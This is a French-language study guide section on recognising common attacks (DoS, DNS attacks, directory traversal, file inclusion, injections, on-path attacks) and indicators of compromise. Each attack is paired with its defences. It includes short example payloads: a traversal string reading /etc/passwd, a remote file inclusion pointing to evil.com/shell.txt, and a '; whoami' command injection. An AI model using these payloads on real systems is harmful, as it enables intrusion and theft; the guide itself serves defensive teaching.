# Section 18 — Malicious Activity

Cette section regroupe les attaques que l'analyste SOC doit savoir **reconnaître** : déni de service, attaques **DNS**, traversée de répertoires et inclusion de fichiers, exécution de code et élévation de privilèges, **rejeu**, attaques **on-path**, **injections**, puis les **indicateurs de compromission** qui révèlent une activité malveillante.

---

## 1. Déni de service

Un **DoS** rend un service indisponible en épuisant ses ressources ; un **DDoS** fait de même depuis **de nombreuses sources**.

| Attaque | Principe |
|:--|:--|
| **Flood** | Volume massif de paquets ou de requêtes |
| **Ping flood** | Requêtes **ICMP** Echo en masse |
| **SYN flood** | **SYN** TCP sans terminer le *three-way handshake* : connexions semi-ouvertes qui saturent le serveur |
| **DNS amplification** | Petites requêtes DNS avec l'**IP de la victime usurpée** : les grosses réponses lui sont **réfléchies** |
| **PDoS** (*Permanent DoS*) | Rend l'appareil **définitivement** inutilisable (firmware détruit) |
| **Fork bomb** | Création récursive de processus jusqu'à épuisement (ce n'est pas un ver) |

| Protection | Effet |
|:--|:--|
| **Flood guard**, **rate limiting** | Limiter les volumes anormaux |
| **Timeouts** | Libérer les connexions incomplètes |
| **IPS** | Bloquer les motifs connus |
| **Filtrage anti-usurpation** | Rejeter les IP sources falsifiées |
| **Protection en amont** (opérateur, CDN, service anti-DDoS) | Absorber avant que le trafic n'arrive |
| Cloud élastique | Absorbe des pics, mais **coûteux** |

| Technique | Effet |
|:--|:--|
| **Blackholing** | **Jette** tout le trafic vers la cible : stoppe l'attaque **et** le trafic légitime |
| **Sinkholing** | **Redirige** le trafic vers une destination contrôlée pour l'analyser |

---

## 2. Les attaques DNS

| Attaque | Principe |
|:--|:--|
| **DNS cache poisoning** | Injecter de **fausses réponses** dans un cache DNS pour rediriger les utilisateurs |
| **DNS amplification** | DDoS par réflexion (voir plus haut) |
| **DNS tunneling** | Cacher des données dans des requêtes DNS : **C2**, **exfiltration** |
| **Domain hijacking** | Prendre le contrôle d'un **nom de domaine** via le compte du registrar |
| **Zone transfer attack** | Obtenir toute la zone DNS via un transfert autorisé à tort |

| Protection | Effet |
|:--|:--|
| **DNSSEC** | **Signe** les réponses : authenticité et intégrité (**ne chiffre pas**) |
| Limiter les **transferts de zone** aux serveurs secondaires | Pas de cartographie du réseau |
| **MFA** + *registry lock* sur le compte du registrar | Contre le domain hijacking |
| Surveiller volumes et noms inhabituels | Détecter le tunneling |

---

## 3. Traversée de répertoires et inclusion de fichiers

| Attaque | Principe | Exemple |
|:--|:--|:--|
| **Directory traversal** | Remonter hors du dossier prévu avec `../` (ou encodé `%2e%2e%2f`) | `?file=../../../../etc/passwd` |
| **LFI** (*Local File Inclusion*) | Faire **inclure** un fichier **local** du serveur | `?page=/var/log/apache2/access.log` |
| **RFI** (*Remote File Inclusion*) | Faire inclure une ressource **distante** | `?page=http://evil.com/shell.txt` |

Défense : ne pas accepter de chemins libres (**liste autorisée** d'identifiants), **normaliser** puis vérifier le chemin final, **moindre privilège** du service, désactiver l'inclusion distante.

---

## 4. Exécution de code et élévation de privilèges

| Notion | Définition |
|:--|:--|
| **ACE** (*Arbitrary Code Execution*) | Exécuter le code **de son choix** |
| **RCE** (*Remote Code Execution*) | ACE déclenchée **à distance** : la plus grave |
| **Élévation verticale** | Gagner des **privilèges supérieurs** (utilisateur → admin/root) |
| **Élévation horizontale** | Accéder au compte d'un **autre utilisateur** de même niveau |

Un code injecté hérite des **privilèges du processus** : d'où le moindre privilège des services.

| Rootkit | Niveau |
|:--|:--|
| **User mode** | Processus et bibliothèques utilisateur (Ring 3) |
| **Kernel mode** | **Noyau** (Ring 0) : contrôle total et dissimulation profonde |

---

## 5. Rejeu et sessions

Une **replay attack** capture une transmission valide et la **renvoie** pour répéter une action ou une authentification.

Protections : **nonces**, numéros de séquence, **horodatages**, jetons à **usage unique** et à expiration courte.

| Attaque | Principe |
|:--|:--|
| **Session hijacking** | Réutiliser un identifiant de session **volé** |
| **Session prediction** | **Deviner** un jeton prévisible |
| **Cookie poisoning** | **Modifier** un cookie pour tromper l'application (ex. `role=admin`) |

| Cookie | Durée |
|:--|:--|
| **Session** | Supprimé à la fermeture du navigateur |
| **Persistent** | Conservé jusqu'à sa date d'expiration |

Protections : HTTPS, jetons aléatoires, `Secure`, `HttpOnly`, `SameSite`, **validation côté serveur** de toute valeur sensible, rotation des identifiants.

---

## 6. Les attaques on-path

L'attaquant se place **sur le chemin** des communications pour les **observer** ou les **modifier** (anciennement *man-in-the-middle*).

| Technique | Principe |
|:--|:--|
| **ARP poisoning** | Fausses réponses ARP : l'IP de la passerelle pointe vers la **MAC de l'attaquant** |
| **DNS poisoning** | Fausses réponses DNS |
| **Rogue WAP** | **Faux point d'accès** Wi-Fi |
| Équipement malveillant | Switch pirate branché sur le réseau |
| **SSL stripping** | Rétrograder **HTTPS en HTTP** |
| **Downgrade** | Forcer un protocole ou un algorithme **plus faible** |
| **Replay** | Renvoyer des données capturées |

Protections : TLS bien configuré et **HSTS**, protocoles obsolètes désactivés, vérification des certificats, **Dynamic ARP Inspection** sur les switches, détection des points d'accès pirates (WIDS).

---

## 7. Les injections

Une **injection** a lieu quand des données de l'utilisateur sont **interprétées comme des instructions**.

| Injection | Cible | Défense |
|:--|:--|:--|
| **SQL** | Base de données | Requêtes paramétrées |
| **LDAP** | Filtre de requête d'**annuaire** | Échappement adapté, validation, moindre privilège du compte d'annuaire |
| **Command** | **Shell** du système (`; whoami`) | Ne pas appeler de shell, arguments séparés, liste autorisée, moindre privilège |
| **Process** | Mémoire d'un **autre processus** | Contrôle des privilèges, EDR, Sysmon (Events 8, 10) |

| Technique de process injection | Principe |
|:--|:--|
| **DLL injection** | Forcer le chargement d'une DLL |
| **Thread execution hijacking** | Détourner un thread existant |
| **Process hollowing** | Vider un processus légitime et le remplir de code malveillant |
| **Process doppelgänging** | Abuser des transactions de fichiers Windows |
| **APC injection** | Exécuter du code via les appels asynchrones d'un thread |
| **PE injection** | Charger un exécutable Windows dans un autre processus |

---

## 8. Les indicateurs de compromission

Un **IOC** est un élément observable qui **peut** signaler une compromission. Isolé, il ne prouve rien : on le **corrèle** avec les journaux d'authentification, les événements système, les flux réseau et l'EDR.

| Indicateur | Pourquoi il est suspect |
|:--|:--|
| **Account lockouts** | Tentatives de deviner des mots de passe |
| **Concurrent sessions** | Compte utilisé depuis des appareils ou lieux inattendus |
| **Blocked content** | Activité bloquée par la politique de sécurité |
| **Impossible travel** | Lieux trop éloignés pour le délai écoulé |
| **Resource consumption** | Pic de CPU, mémoire, réseau ou stockage |
| **Resource inaccessibility** | Fichiers ou services indisponibles (ransomware) |
| **Out-of-cycle logging** | Événements à des horaires ou fréquences inhabituels |
| **Published / documented** | Fuite annoncée publiquement : à vérifier |
| **Missing logs** | Journaux supprimés ou altérés (ou panne technique) |

---

> [!TIP]
> **À retenir**
> - **SYN flood** = connexions semi-ouvertes, **DNS amplification** = réflexion avec IP usurpée ; **blackhole** jette, **sinkhole** redirige.
> - **DNSSEC** signe sans chiffrer ; **DNS tunneling** = C2 / exfiltration.
> - **Traversal** = `../`, **LFI** local, **RFI** distant ; **RCE** = exécution à distance ; élévation **verticale** (plus de droits) ou **horizontale** (autre utilisateur).
> - **On-path** : ARP poisoning, rogue WAP, SSL stripping ; **replay** contré par nonces et horodatages.
